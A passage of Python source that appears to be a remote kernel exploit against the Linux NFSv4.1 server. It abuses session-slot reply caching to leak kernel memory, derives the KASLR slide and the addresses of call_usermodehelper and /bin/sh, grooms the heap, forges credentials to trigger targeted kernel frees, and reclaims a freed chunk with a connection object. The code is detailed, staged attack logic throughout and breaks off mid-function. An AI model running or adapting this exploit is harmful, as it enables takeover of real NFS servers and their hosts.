        self.succ, self.offsets, self.seqid = {}, {}, {}
        self.tainted, self.windows = set(), []
        self.armed = self.armed_at = None
        self.armed_log = []            # every (sid, w, t) we ever armed
        self.last_blob = self.last_view = None
        self.slot_page = self.win_base = self.succ_off = None
        self.anchor_blob = self.anchor_succ_off = None
        self.vehicles, self.socks = [], []
        self.X = self.slide = None
        self.freed = set()
        self.ident = None
        self.idents = []
        self.ident_sid = {}
        self.sessions = {}
        self.last_renew = time.time()
        self.renewals = 0
        self.temp_conns = 0
        self.created_sids = []
        self.conn_raw = None
        self.a_landed = False
        self.parked = None

    def log(self, fmt, *a):
        self._log("%6.1fs %s" % (time.time() - self.t0, fmt % a if a else fmt))

    # -- budget, lease and abort ----------------------------------------------
    def gate_budget(self):
        """Keep the armed period short and renew the lease.

        CORRECTION 7: while a slot is armed the renewal is a REPLAY of that
        slot (same seqid, cachethis=1, AUTH_NULL): one RPC, one fresh window,
        no store and therefore no free_svc_cred() on the forged cred.  Before
        the arm the carrier SEQUENCE renews the client lease.
        """
        now = time.time()
        el = 0.0 if self.armed_at is None else now - self.armed_at
        need(el <= self.p.armed_budget, "armed for %.0f s (budget %.0f s)",
             el, self.p.armed_budget)
        if self.armed and self.armed.get("seqid") is not None:
            if keeper_due(self.last_renew, now, self.p.renew_period):
                self.renew()
        elif now - self.last_renew > self.p.renew_period and self.carrier:
            self.cn.keepalive(self.carrier)
            self.last_renew = now

    def renew(self):
        """CORRECTION 7: renew by replay -- never by a store."""
        need(self.armed and self.armed.get("seqid") is not None,
             "no armed slot to renew")
        blob, sq = self.do_replay(self.armed["sid"], self.armed["t"],
                                  self.armed["status"],
                                  seqid=self.armed["seqid"], label="renew")
        need(blob is not None, "renewal replay returned no window")
        self.last_renew = time.time()
        self.renewals += 1
        self.windows.append(blob)
        self.rd["windows"] = len(self.windows)
        self.last_blob = blob
        self.last_view = PageView(blob, next_page_off(self.succ_off),
                                  self.slot_page + 0x1000, self.idents)
        return blob

    def park(self, why):
        """Abort-to-park (SPEC2 I3): after kfree(A), fd X must never be closed
        -- a freed conn keeps u.list.next while +0x20 is the SLUB freepointer,
        so close() runs __list_del_entry_valid() on garbage.  Fork a keeper."""
        if not self.p.park or self.X is None:
            self.parked = dict(op="none", why=why)
            return self.parked
        fds = [self.X.t.s.fileno()] + [t.s.fileno() for t in self.socks if not t.closed]
        try:
            pid = os.fork()
        except OSError as exc:                     # noqa: BLE001
            self.parked = dict(op="fork-failed", why="%s (%r)" % (why, exc))
            self.log("[!] cannot park fds (%r): leaving them open in this process", exc)
            return self.parked
        if pid == 0:                               # child: hold the fds forever
            try:
                while True:
                    time.sleep(3600)
            except BaseException:                  # noqa: BLE001
                os._exit(0)
        self.parked = dict(op="park", pid=pid, fds=fds, why=why,
                           note="the keeper child holds every socket; this "
                                "process must not close them")
        self.log("[!] parked %d fd(s) in pid %d (%s)", len(fds), pid, why)
        self.X = None                              # never closed by us now
        self.socks = []
        return self.parked

    def disarm_all(self, quiet=False):
        """CORRECTION 7: abandoning disarms *every* slot we ever armed (gi=0,
        uid/gid 0xFFFFFFFE, datalen 0).  Otherwise the client lease eventually
        expires, the laundromat destroys the session and free_svc_cred() ->
        put_group_info(GROUP_INFO) oopses on the read-only IDT page."""
        todo, left = list(self.armed_log), []
        for a in todo:
            if a.get("w") is None:
                continue
            try:
                st = self.store(a["sid"], a["w"], disarm_tag(), "disarm")
                if st not in (E_OK, E_MISORDERED, E_CONN_NOT_BOUND):
                    left.append(a)
            except Exception as exc:                    # noqa: BLE001
                left.append(a)
                if not quiet:
                    self.log("[!] disarm of writer %d failed: %r", a["w"], exc)
        self.armed_log = left
        if self.armed:
            self.armed["disarmed"] = not left
        if not quiet:
            self.log("[!] disarmed %d armed slot(s), %d left",
                     len(todo) - len(left), len(left))
        return len(left)

    def disarm_now(self):
        """Abandon path: everything disarmed, the armed session never destroyed."""
        return self.disarm_all()

    # -- slot primitives -------------------------------------------------------
    def store(self, sid, idx, tag, label="store", succ=None):
        """One cachethis=1 SEQUENCE with `tag`.  Refuses a writer whose successor
        is unknown (the copy could cross into the next page) and a slot whose
        cred is GROUP_INFO (nfsd4_store_cache_entry -> free_svc_cred() ->
        put_group_info() on the read-only IDT page)."""
        need((succ if succ is not None else self.succ).get(idx) is not None,
             "store on slot %d with unknown successor (page-cross risk)", idx)
        need((sid, idx) not in self.tainted,
             "store on slot %d whose cred is GROUP_INFO", idx)
        sq = next_seqid(self.seqid, sid, idx)
        st = self.cn.sequence(sid, sq, 1, idx, tag=tag, label=label)[0]
        self.seqid[(sid, idx)] = sq + 1
        return st

    def mark(self, sid, idx):
        """21-byte discovery mark (uid/gid 0xFFFFFFFE, gi=GROUP_INFO); its 68-byte
        copy reaches Succ+0x2A only.  A misordered reply stores nothing, so
        walking the seqid forward is free."""
        sq = next_seqid(self.seqid, sid, idx)
        st = None
        for cand in (sq, sq + 1, sq + 2):
            st = self.cn.sequence(sid, cand, 1, idx, tag=C2.build_mark(MARK_L),
                                  label="mark")[0]
            if st != E_MISORDERED:
                self.seqid[(sid, idx)] = cand + 1
                return st
        return st

    def prime(self, sid, n, ident, cachethis=0):
        """One AUTH_UNIX SEQUENCE per slot: uid_base+i and the identity's 14
        gids (or none for a 0-gid session)."""
        ok = 0
        for i in range(n):
            gids = ident.gids(i) if ident.ngids else []
            if self.cn.sequence(sid, 1, cachethis, i,
                                cred=cred_unix(ident.uid(i), 0, gids),
                                label="prime")[0] == E_OK:
                ok += 1
                self.seqid[(sid, i)] = 2
        return ok

    def prime_veh(self, sid, n, base_uid):
        ok = 0
        for i in range(n):
            if self.cn.sequence(sid, 1, 0, i, cred=cred_unix(base_uid + i, 0, []),
                                label="prime")[0] == E_OK:
                ok += 1
                self.seqid[(sid, i)] = 2
        return ok

    # -- arm / replay / re-leak ------------------------------------------------
    def arm(self, sid, w):
        """Send the arm store plan for writer w and verify its successor before
        any replay (CORRECTION 4).  Refuses (never replays) when sl_status would
        not read as nfserr_replay_cache."""
        need(self.succ.get(w) is not None, "arm on slot %d without successor", w)
        off = self.offsets.get(w)
        if off is not None:
            need(store_is_page_safe(off, ARM_COPY), "arm on slot %d (offset "
                 "%#03x) would cross into the next page", w, off)
        ap = arm_plan(self.p.arm_mode)
        sent = []
        for label, tag in ap["plan"]:
            sent.append((label, self.store(sid, w, tag, label)))
            if label == "arm_one" and ap["mode"] == "auto":
                break                      # verify before the two-store fallback
        applied = [lb for lb, _st in sent]
        pred = predict_plan([(lb, tg) for lb, tg in ap["plan"] if lb in applied])
        ok = pred["replayable"]
        if not ok and ap["mode"] == "auto" and len(ap["plan"]) > 1:
            for label, tag in ap["plan"][1:]:
                if label == "arm_one":
                    continue
                sent.append((label, self.store(sid, w, tag, label)))
            pred = predict_plan(ap["plan"])
            ok = pred["replayable"]
            self.log("[P3] one-store form not replayable (%s); fell back to "
                     "corrupt_tag+short_tag", ap["one_pred"]["status"] and
                     "%#010x" % ap["one_pred"]["status"])
        elif ap["mode"] == "auto" and ok:
            self.log("[P3] one-store form verified replayable")
        assert_replayable(pred, "arm of slot %d" % w)
        return dict(sent=sent, pred=pred, plan=ap)

    def do_replay(self, sid, t, status, seqid=None, label="replay"):
        """Replay the armed slot.  `seqid` (once known) is sent alone -- a
        candidate list is only used on the very first replay, and never
        contains sl_seqid+1."""
        cands = [seqid] if seqid is not None else replay_candidates(status)
        for sq in cands:
            _st, body, full = self.cn.sequence(sid, sq, 1, t, label=label)
            blob = full[-self.p.datalen:] if len(full) >= self.p.datalen else None
            if blob is not None:
                return blob, sq
        return None, None

    def arm_and_leak(self, w, sid=None):
        """Arm writer w, replay its successor, return the window."""
        sid = sid or self.vsid
        t = self.succ.get(w)
        need(t is not None, "slot %d has no successor", w)
        info = self.arm(sid, w)
        blob, sq = self.do_replay(sid, t, info["pred"]["reply_status"])
        if blob is None:
            return None, dict(w=w, t=t, info=info)
        self.armed_log.append(dict(sid=sid, w=w, t=t))
        self.armed = dict(sid=sid, w=w, t=t,
                          t_off=self.offsets.get(t),
                          status=info["pred"]["reply_status"], seqid=sq,
                          pred=info["pred"], plan=info["plan"]["mode"])
        self.armed_at = self.armed_at or time.time()
        self.last_renew = time.time()
        self.windows.append(blob)
        self.rd["windows"] = len(self.windows)
        return blob, dict(w=w, t=t, info=info, seqid=sq)

    def releak(self, why=""):
        """Fresh window from the armed slot (SPEC2 I4: every irreversible action
        is preceded by one; a replay stores nothing, so it is free)."""
        need(self.armed is not None and self.armed.get("seqid") is not None,
             "no armed slot to re-leak (%s)", why)
        self.gate_budget()
        blob, _sq = self.do_replay(self.armed["sid"], self.armed["t"],
                                   self.armed["status"], seqid=self.armed["seqid"])
        need(blob is not None, "re-leak failed (%s)", why)
        assert_window(blob, self.win_base, self.succ_off, self.idents, "re-leak")
        self.last_blob = blob
        self.last_view = PageView(blob, next_page_off(self.succ_off),
                                  self.slot_page + 0x1000, self.idents)
        return blob

    # -- P0 bootstrap ----------------------------------------------------------
    def p0(self):
        self.clid = self.cn.exchange_id()
        carrier, cached, reqs = self.cn.create_session(self.p.maxresp_cached, 4)
        self.carrier = carrier
        need(cached == self.p.maxresp_cached, "granted maxresp_cached=%d", cached)
        rc = self.cn.reclaim_complete(carrier)
        self.dirfh = self.cn.export_fh(carrier)
        self.fh = (self.cn.lookup_fh(carrier, self.dirfh, b"LISEZMOI.txt")
                   or self.cn.lookup_fh(carrier, self.dirfh, self.p.proof))
        need(self.fh is not None, "no usable file handle in the export")
        polls = self.cn.wait_grace(carrier, self.fh, self.clid)
        self.log("[P0] clientid=%016x carrier=%s cached=%d maxreqs=%d "
                 "RECLAIM_COMPLETE=%s fh=%s grace polls=%d", self.clid,
                 carrier.hex(), cached, reqs, rc, self.fh.hex(), polls)
        self.rd["phases"]["0"] = dict(clid="%016x" % self.clid,
                                      carrier=carrier.hex(), cached=cached,
                                      maxreqs=reqs, grace_polls=polls)

    # -- P1 victim + permutation discovery -------------------------------------
    def p1_victim(self, index=0):
        n = self.p.victim_slots
        self.ident = make_ident(index, nslots=n)
        assert_unique_identities(self.idents + [self.ident])
        self.idents.append(self.ident)
        sid, cached, reqs = self.cn.create_session(self.p.maxresp_cached, n,
                                                   "create_victim")
        need(cached == self.p.maxresp_cached and reqs >= n, "granted cached=%d "
             "maxreqs=%d (need %d/%d)", cached, reqs, self.p.maxresp_cached, n)
        ok = self.prime(sid, n, self.ident, cachethis=0)
        need(ok >= n - 2, "only %d/%d slots primed", ok, n)
        self.log("[P1] victim %s ident %s (%d/%d slots primed, cachethis=0: no "
                 "OOB copy)", sid.hex(), self.ident, ok, n)
        self.vsid = sid
        self.ident_sid[self.ident.tag] = sid
        self.armed = dict(sid=sid, w=None, t=None, status=None, seqid=None)
        self.succ = {i: None for i in range(n)}
        for rnd in range(self.p.discovery_rounds):
            self.discover(sid, n)
            if rnd + 1 < self.p.discovery_rounds:
                self.repair_marked(sid)
        found = len([1 for v in self.succ.values() if v is not None])
        need(found >= 8, "only %d successors found: discovery failed", found)
        self.repair_marked(sid)
        self.log("[P1] %d/%d writers attributed", found, n)
        self.rd["phases"]["1"] = dict(sid=sid.hex(), ident=self.ident.tag,
                                      uid_base=self.ident.uid_base,
                                      gid_base=self.ident.gid_base,
                                      primed=ok, pairs=found)

    def discover(self, sid, nslots):
        """mark(w) then probe every slot; a single 10076 hit attributes the pair."""
        todo = [i for i in range(nslots) if self.succ.get(i) is None]
        while todo:
            cand = [w for w in C2.mark_order({w: self.succ.get(w)
                                              for w in range(nslots)}, nslots)
                    if w in todo]
            if not cand:
                break
            w = cand[0]
            todo.remove(w)
            if (sid, w) in self.tainted:
                continue
            st = self.mark(sid, w)
            if st not in (E_OK, E_CONN_NOT_BOUND):
                continue
            known = set(v for v in self.succ.values() if v is not None)
            hits = [k for k in range(nslots) if k != w and k not in known
                    and self.cn.sequence(sid, MARKSEQ, 1, k,
                                         label="probe")[0] == E_FALSE_RETRY]
            self.succ[w] = hits[0] if len(hits) == 1 else None
            if self.succ[w] is not None:
                self.tainted.add((sid, self.succ[w]))
                self.seqid[(sid, self.succ[w])] = (model_seqid(st) or 0) + 1
        return len([1 for v in self.succ.values() if v is not None])

    def repair_marked(self, sid):
        """Disarm every marked successor, then re-prime it with a real 14-gid
        group_info (cachethis=0) so it can be a writer again and the record run
        above the anchor stays complete."""
        pred = {k: w for w, k in self.succ.items() if k is not None}
        for (s, t) in sorted(self.tainted):
            if s != sid or pred.get(t) is None:
                continue
            sq = (model_seqid(self.store(sid, pred[t], disarm_tag(), "disarm"))
                  or 0) + 1
            if self.cn.sequence(sid, sq, 0, t,
                                cred=cred_unix(self.ident.uid(t), 0,
                                               self.ident.gids(t)),
                                label="reprime")[0] == E_OK:
                self.seqid[(sid, t)] = sq + 1
                self.tainted.discard((s, t))
        self.log("[P1] %d slot(s) still marked after the repair pass",
                 len([1 for (s, _t) in self.tainted if s == sid]))

    # -- P2 window base + page offsets -----------------------------------------
    def anchor_candidates(self):
        """(writer, slot, offset) with a known successor, best anchor first."""
        out = []
        for w, t in self.succ.items():
            if t is None:
                continue
            off = self.offsets.get(t)
            if off is None or not arm_ok(off):
                continue
            out.append((w, t, off))
        out.sort(key=lambda x: (x[2] != self.p.arm_off,
                                -next_page_bytes(x[2]), x[0]))
        return out

    def p2_anchor(self):
        cands = self.anchor_candidates()
        need(cands, "no writer with a calibrated mid-page successor")
        for tried, (w, t, off) in enumerate(cands):
            if tried >= self.p.anchor_attempts:
                break
            blob, _info = self.arm_and_leak(w)
            if not blob:
                continue
            an = analyse_window(blob, self.idents, self.p.anchor_min_votes)
            if not an["ok"]:
                self.log("[P2] w=%d t=%d off=%#x: %s", w, t, off, an["why"])
                continue
            self.win_base, self.anchor_blob = an["base"], blob
            self.anchor_succ_off = an["succ_off"]
            self.succ_off = an["succ_off"]
            self.slot_page = an["base"] - (an["base"] & 0xFFF)
            self.offsets = chain_from_succ(self.succ, t, an["succ_off"],
                                           self.p.victim_slots)
            need(self.offsets.get(w) == an["succ_off"] - SLOT_STRIDE,
                 "permutation walk disagrees with the leak (w=%d)", w)
            self.log("[P2] w=%d -> t=%d at %#x; base=%#x page=%#x (%d vote(s) "
                     "from %d record(s)); next page at blob+%#x = %#x (%d B)",
                     w, t, an["succ_off"], an["base"], self.slot_page,
                     an["votes"]["pairs"], an["votes"]["records"], an["nxt"],
                     self.slot_page + 0x1000, an["next_page_bytes"])
            self.rd["phases"]["2"] = dict(w=w, t=t, base="%#x" % an["base"],
                                          succ_off=an["succ_off"],
                                          slot_page="%#x" % self.slot_page,
                                          votes=an["votes"]["pairs"],
                                          vote_records=an["votes"]["records"],
                                          labelled=len(self.offsets),
                                          next_page_off=an["nxt"])
            return True
        return False

    def arm_stores(self, sid, w, tags):
        """Send an explicit (label, tag) store list to writer w."""
        sent = [(label, self.store(sid, w, tag, label)) for label, tag in tags]
        return sent, predict_plan(tags)

    def fresh_lower_window(self, prev, prev_off, t_off, pred):
        """CORRECTION 4: read the armed slot's OWN record out of a *fresh*
        replay of the still-armed previous anchor (a window armed at a lower
        offset covers every slot above it).  Returns None when unavailable."""
        if not (self.p.arm_verify_blob and prev and prev.get("seqid") is not None
                and prev_off is not None and t_off is not None and t_off > prev_off):
            return None
        blob, _sq = self.do_replay(prev["sid"], prev["t"], prev["status"],
                                   seqid=prev["seqid"], label="verify")
        if blob is None:
            return None
        return verify_arm_from_blob(blob, prev_off, t_off, pred)

    def p3_arm(self):
        """CORRECTION 1 + 4: move the anchor to ARM_OFF and prove the armed
        record before the replay that trusts it.

        The one-store form is *sent* first when the mode allows it, then the
        previous (still armed) anchor is replayed to read the new record out of
        the blob; if sl_status is not nfserr_replay_cache the two-store form is
        sent to the same writer (the fallback) and verified again.
        """
        need(self.armed is not None and self.armed.get("seqid") is not None,
             "P3 without an armed slot")
        if self.succ_off == self.p.arm_off:
            self.log("[P3] anchor already at ARM_OFF %#x (%d record(s) above, "
                     "%d B of the next page)", self.succ_off,
                     slots_above(self.succ_off), next_page_bytes(self.succ_off))
            self.rd["phases"]["3"] = dict(succ_off=self.succ_off, kept=True)
            return True
        w, t = find_writer(self.succ, self.offsets, self.p.arm_off)
        if w is None:
            self.log("[P3] no calibrated writer reaches ARM_OFF %#x: keeping %#x",
                     self.p.arm_off, self.succ_off)
            self.rd["phases"]["3"] = dict(succ_off=self.succ_off, kept=True,
                                          why="no writer at ARM_OFF")
            return True
        prev, prev_off = dict(self.armed), self.succ_off
        mode = self.p.arm_mode
        first = arm_plan("one" if mode in ("one", "auto") else "two")
        sent, pred = self.arm_stores(self.vsid, w, first["plan"])
        ver = self.fresh_lower_window(prev, prev_off, self.p.arm_off, pred)
        fell = None
        if ver is not None and not ver.get("visible"):
            ver = None
        if ver is not None:
            self.log("[P3] one-store/first form read back from the blob: %s "
                     "(sl_status %#010x)", "all 8 fields match" if ver["all_match"]
                     else "MISMATCH %s" % [k for k, v in ver.items() if v is False],
                     ver["rec"]["status"] or 0)
            if not (ver["all_match"] and ver["replayable"]) and mode == "auto":
                sent2, pred = self.arm_stores(self.vsid, w, arm_plan("two")["plan"])
                sent = sent + sent2
                fell = "sl_status was not nfserr_replay_cache"
                ver = self.fresh_lower_window(prev, prev_off, self.p.arm_off, pred)
                if ver is not None and not ver.get("visible"):
                    ver = None
                self.log("[P3] fell back to corrupt_tag+short_tag on writer %d "
                         "(%s)", w, fell)
        if ver is not None:
            need(ver["replayable"],
                 "the blob says the record at %#x is NOT replayable (%s): "
                 "refusing to replay (it would store and fault)",
                 self.p.arm_off, [k for k, v in ver.items()
                                  if v is False and k not in ("rec", "o")])
            if not ver["all_match"]:
                self.log("[P3] the model and the blob disagree on %s; the blob "
                         "wins", [k for k, v in ver.items()
                                  if v is False and k not in ("rec", "o")])
            pred = dict(pred, **ver["rec"])
            pred["replayable"] = True
            self.log("[P3] armed record verified from the blob: sl_status "
                     "0xfa2a0000, seqid %#x, datalen %d, flags %#x",
                     pred["seqid"], pred["datalen"], pred["flags"])
        else:
            assert_replayable(pred, "arm at %#x (model only: no lower window)"
                              % self.p.arm_off)
        # a verified record gives the exact seqid: no candidate guessing
        blob, sq = self.do_replay(self.vsid, t, pred["reply_status"],
                                  seqid=pred["seqid"] if ver is not None else None)
        if blob is None:
            self.log("[P3] arm of writer %d produced no window; keeping %#x", w,
                     self.succ_off)
            return True
        an = analyse_window(blob, self.idents, self.p.anchor_min_votes)
        if not an["ok"]:
            self.log("[P3] ARM_OFF arm rejected (%s); keeping %#x", an["why"],
                     self.succ_off)
            return True
        self.armed_log.append(dict(sid=self.vsid, w=w, t=t))
        self.armed = dict(sid=self.vsid, w=w, t=t, t_off=self.p.arm_off,
                          status=pred["reply_status"], seqid=sq, pred=pred,
                          plan=mode)
        self.armed_at = self.armed_at or time.time()
        self.last_renew = time.time()
        self.windows.append(blob)
        self.rd["windows"] = len(self.windows)
        self.win_base, self.anchor_blob = an["base"], blob
        self.anchor_succ_off = self.succ_off = an["succ_off"]
        self.slot_page = an["base"] - (an["base"] & 0xFFF)
        self.offsets = chain_from_succ(self.succ, t, an["succ_off"],
                                       self.p.victim_slots)
        self.last_blob = blob
        self.last_view = PageView(blob, next_page_off(self.succ_off),
                                  self.slot_page + 0x1000, self.idents)
        self.log("[P3] w=%d -> t=%d at %#x: base=%#x, next page at blob+%#x "
                 "(%d B of it visible)", w, t, an["succ_off"], an["base"],
                 an["nxt"], an["next_page_bytes"])
        self.rd["phases"]["3"] = dict(w=w, t=t, succ_off=an["succ_off"],
                                      base="%#x" % an["base"],
                                      next_page_off=an["nxt"],
                                      arm_mode=mode, fell_back=fell,
                                      verified_from_blob=bool(ver is not None))
        return True

    # -- P4 grooming and the watched page --------------------------------------
    def groom(self):
        """Bait before the window matters: M sessions whose slots each carry a
        distinct 14-gid group_info, and/or N singleton nfsd4_conns on fresh
        transports.  [MEASURE] the adjacency rate this buys."""
        mode = self.p.groom
        need(mode in ("none", "conns", "gi", "both"), "unknown groom mode %r", mode)
        for i in range(self.p.groom_gi_sessions if mode in ("gi", "both") else 0):
            gi = make_ident(100 + i, tag="g%02d" % i)
            assert_unique_identities(self.idents + [gi])
            sid, _c, _r = self.cn.create_session(self.p.maxresp_cached,
                                                 self.p.victim_slots,
                                                 "groom_session")
            self.idents.append(gi)
            self.ident_sid[gi.tag] = sid
            self.log("[P4] groom: %s primed %d slots with 14-gid creds",
                     sid.hex(), self.prime(sid, self.p.victim_slots, gi, 0))
        made = 0
        for _ in range(self.p.groom_conns if mode in ("conns", "both") else 0):
            c = Transport(self.p.host, self.p.port, self.stats, "groom")
            st, body, _f = c.call(compound(b"", [p32(OP_BIND_CONN) + self.carrier
                                                 + p32(1) + p32(0)]),
                                  label="bind_conn")
            ops = walk(body)[1]
            if st == E_OK and ops and not ops[0][1]:
                made += 1
                self.socks.append(c)
            else:
                c.close()                         # CORRECTION 6: close failures
        if mode in ("conns", "both"):
            self.log("[P4] groom: %d singleton nfsd4_conns on fresh transports",
                     made)

    def p4_target(self):
        self.groom()
        page_base = self.slot_page + 0x1000
        for _attempt in range(self.p.target_attempts):
            blob = self.releak("target")
            view = PageView(blob, next_page_off(self.succ_off), page_base,
                            self.idents)
            tgt = pick_target(view, self.ident)
            kinds = {}
            for k in range(len(view.raw) // C64):
                kinds[view.kind(k)] = kinds.get(view.kind(k), 0) + 1
            if tgt is None:
                self.log("[P4] watched page %#x: no 3-run of the victim's "
                         "group_infos (%s)", page_base, kinds)
                continue
            self.log("[P4] watched page %#x: run %s -> A=%#x S=%#x T=%#x (%s)",
                     page_base, tgt["run"][:5], tgt["A"], tgt["S"], tgt["T"],
                     kinds)
            tgt["page_base"] = page_base
            self.rd["phases"]["4"] = dict(page="%#x" % page_base,
                                          run=tgt["run"][:8],
                                          gidx=tgt["gidx"],
                                          A="%#x" % tgt["A"])
            return tgt
        return None

    # -- P5 slide (before the first free) --------------------------------------
    def p5_slide(self):
        need(self.windows, "no window to vote the slide on")
        slide, info = vote_slide_strict(self.windows, self.p.slide_min_hits,
                                        self.p.slide_ratio)
        need(slide is not None, "slide unavailable (pass 1, %d window(s)): no "
             "core-text anchor; aborting before any free", len(self.windows))
        assert_slide(slide)
        self.slide = slide
        self.log("[P5] KASLR slide %#x (%s, %d hits vs %d): _text=%#x cumh=%#x "
                 "/bin/sh=%#x", slide, info["how"], info["best_hits"],
                 info["second"], C2.KTEXT + slide, C2.KTEXT + slide + C2.CUMH_OFF,
                 C2.KTEXT + slide + C2.SH_OFF)
        self.rd["phases"]["5"] = dict(slide="%#x" % slide, how=info["how"],
                                      best_hits=info["best_hits"],
                                      second=info["second"])
        return slide

    # -- P6 vehicles and the conn landing --------------------------------------
    def prepare_vehicles(self):
        for i in range(self.p.vehicles):
            v = self.new_vehicle("v%d" % i)
            if v is not None:
                self.vehicles.append(v)
        need(len(self.vehicles) >= 2, "only %d usable vehicle(s)", len(self.vehicles))
        self.log("[P6] %d vehicles ready, pairs %s", len(self.vehicles),
                 [len(v["pairs"]) for v in self.vehicles])

    def new_vehicle(self, tag):
        """A session with its own (src,dst) permutation and every marked slot
        disarmed; 0-gid creds (kmalloc-8) so only our forges touch kmalloc-64."""
        n = self.p.vehicle_slots
        sid, cached, reqs = self.cn.create_session(self.p.maxresp_cached, n,
                                                   "create_vehicle")
        if cached != self.p.maxresp_cached or reqs < n:
            return None
        base = UID_VEH + 0x100 * (len(self.sessions) % 16)
        if self.prime_veh(sid, n, base) < n - 2:
            return None
        self.sessions["veh:%s" % tag] = dict(sid=sid, nslots=n)
        saved, self.succ = self.succ, {i: None for i in range(n)}
        try:
            self.discover(sid, n)
            pred = {k: w for w, k in self.succ.items() if k is not None}
            for (vs, vt) in sorted(self.tainted):
                if vs == sid and pred.get(vt) is not None:
                    self.store(sid, pred[vt], disarm_tag(), "disarm", succ=self.succ)
                    self.tainted.discard((vs, vt))
            pairs, vsucc = self.vehicle_pairs(self.succ), dict(self.succ)
        finally:
            self.succ = saved
        if len(pairs) < 3:
            self.log("[P6] vehicle %s: %d pairs only, discarded", tag, len(pairs))
            return None
        self.log("[P6] vehicle %s %s: %d disjoint (src,dst) pairs", tag, sid.hex(),
                 len(pairs))
        return dict(tag=tag, sid=sid, pairs=pairs, succ=vsucc, dst={})

    @staticmethod
    def vehicle_pairs(succ):
        """(src,dst) with a known successor, both ends unused, ascending dst index
        (= the order free_session_slots walks se_slots[])."""
        out, used = [], set()
        for src in sorted(succ):
            dst = succ[src]
            if dst is None or src in used or dst in used:
                continue
            out.append((src, dst))
            used.update((src, dst))
        return sorted(out, key=lambda p: p[1])

    @staticmethod
    def single_plan(veh, addr, name="-"):
        src, dst = veh["pairs"][0]
        return [dict(name=name, addr=addr, src_idx=src, dst_idx=dst)]

    def take_vehicle(self, why="repair"):
        if len(self.vehicles) > 1:
            return self.vehicles.pop(0)
        v = self.new_vehicle("rp")
        need(v is not None, "no vehicle left for %s", why)
        return v

    def forge_and_destroy(self, veh, plan):
        """One forge store per (src,dst) pair (the last store on a src wins), then
        DESTROY in a one-op compound so free_session_slots() runs in this
        request's context."""
        for p in plan:
            need((p["src_idx"], p["dst_idx"]) in veh["pairs"],
                 "vehicle %s already used pair %s", veh["tag"],
                 (p["src_idx"], p["dst_idx"]))
            need(self.store(veh["sid"], p["src_idx"], C2.build_forge(p["addr"]),
                            "forge", succ=veh["succ"]) == E_OK,
                 "forge store on vehicle slot %d failed", p["src_idx"])
            veh["pairs"].remove((p["src_idx"], p["dst_idx"]))
        st, body, _f = self.cn.call([p32(OP_DESTROY) + veh["sid"]], label="destroy")
        ops = walk(body)[1]
        self.log("[P6] DESTROY %s -> %s; kfree order %s", veh["tag"],
                 ops[0][1] if ops else st,
                 ["%s@%#x" % (p["name"], p["addr"]) for p in plan])
        return plan

    def free_by_forge(self, name, addr):
        need(addr not in self.freed, "%s@%#x already freed (double free)", name, addr)
        v = self.take_vehicle("forge-" + name)
        self.forge_and_destroy(v, self.single_plan(v, addr, name))
        self.freed.add(addr)
        return "forge"

    # -- own-slot free (CORRECTION 5) ------------------------------------------
    def slot_of_chunk(self, addr):
        """(sid, ident, idx) of the slot that owns the group_info at `addr`,
        from the last leak: a visible record whose cr_group_info == addr wins,
        else the chunk's own gid index of a known identity."""
        if self.last_blob is not None:
            for r in slot_records(self.last_blob, self.idents):
                if r["gi"] == addr:
                    sid = self.ident_sid.get(r["ident"].tag)
                    if sid is not None:
                        return sid, r["ident"], r["idx"]
        st, who, idx = self.last_view.gi_at(addr) if self.last_view else (None, None, None)
        if st == "live" and who is not None:
            sid = self.ident_sid.get(who.tag)
            if sid is not None:
                return sid, who, idx
        return None

    def own_slot_free(self, name, addr, sid, ident, idx):
        """CORRECTION 5: free the chunk through its OWN owner slot.

        SEQUENCE(cachethis=0, seqid = sl_seqid+1) -> nfsd4_store_cache_entry()
        -> free_svc_cred(&slot->sl_cred) -> put_group_info(gi) -> usage 1->0 ->
        groups_free(): exactly one free of exactly that chunk, and cachethis=0
        skips read_bytes_from_xdr_buf() so there is no OOB copy.
        """
        need(addr not in self.freed, "%s@%#x already freed (double free)", name, addr)
        need(not (self.armed and self.armed.get("t") == idx
                  and self.armed.get("sid") == sid),
             "refusing to store on the armed slot %d (its cred is GROUP_INFO)", idx)
        st, who, gi2 = self.last_view.gi_at(addr) if self.last_view else (None, None, None)
        need(st == "live" and who is ident and gi2 == idx,
             "%s@%#x is not ours_live (state %s, ident %s, idx %s): freeing it "
             "would be a blind kfree", name, addr, st,
             getattr(who, "tag", None), gi2)
        sq = next_seqid(self.seqid, sid, idx)
        st = self.cn.sequence(sid, sq, 0, idx,
                              cred=cred_unix(ident.uid(idx), 0, []),
                              label="free_own")[0]
        need(st == E_OK, "own-slot free of %s@%#x (slot %d, seqid %d) -> %s",
             name, addr, idx, sq, st)
        self.seqid[(sid, idx)] = sq + 1
        self.freed.add(addr)
        self.log("[P7] %s@%#x freed through its own slot %d (seqid %d, "
                 "cachethis=0 -> put_group_info 1->0)", name, addr, idx, sq)
        return "own"

    def free_chunk(self, name, addr, kind=None):
        """Route a kfree: own slot for S/T (CORRECTION 5), forge otherwise."""
        if kind is None:
            st, _who, _i = self.last_view.gi_at(addr) if self.last_view else (None, None, None)
            kind = "group_info" if st == "live" else (st or "absent")
        route = free_route(name, kind, self.p.free_route)
        if route == "own":
            owner = self.slot_of_chunk(addr)
            if owner is not None:
                return self.own_slot_free(name, addr, *owner)
            self.log("[P7] %s@%#x: owner slot unknown, falling back to the "
                     "cr_principal forge", name, addr)
        return self.free_by_forge(name, addr)

    # -- conn landing (CORRECTION 6) ------------------------------------------
    def _conn_at(self, A, page_base):
        view = PageView(self.releak("land"), next_page_off(self.succ_off),
                        page_base, self.idents)
        return view.conn(view.index_of(A))

    def _adopt(self, c, chunk, A, nsock, how):
        C2.assert_conn(chunk)
        C2.assert_singleton(chunk)
        C2.assert_persession(chunk)
        self.X = c
        self.log("[P6] conn landed at A=%#x after %d socket(s) (%s): xp=%#x "
                 "ses=%#x cb=%#x flags=%d nx=pr=%#x", A, nsock, how, chunk["xp"],
                 chunk["ses"], chunk["cb"], chunk["flags"], chunk["nx"])
        return chunk

    def land_fresh(self, A, tgt, attempts):
        """(a) one fresh EXCHANGE_ID + CREATE_SESSION(1) socket per attempt."""
        page_base = tgt["page_base"]
        for k in range(attempts):
            self.gate_budget()
            need(temp_conn_ok(self.temp_conns, self.p.nfsd_threads,
                              self.p.temp_conn_cap),
                 "temp-conn cap reached (%d): the landing loop must stop",
                 self.temp_conns)
            c = None
            try:
                c = Client(self.p.host, self.p.port, self.stats, "x%d" % k)
                c.create_session(self.p.maxresp_cached, 1, "x_session")
                self.temp_conns += 1
                self.created_sids.append(c.sids[-1])
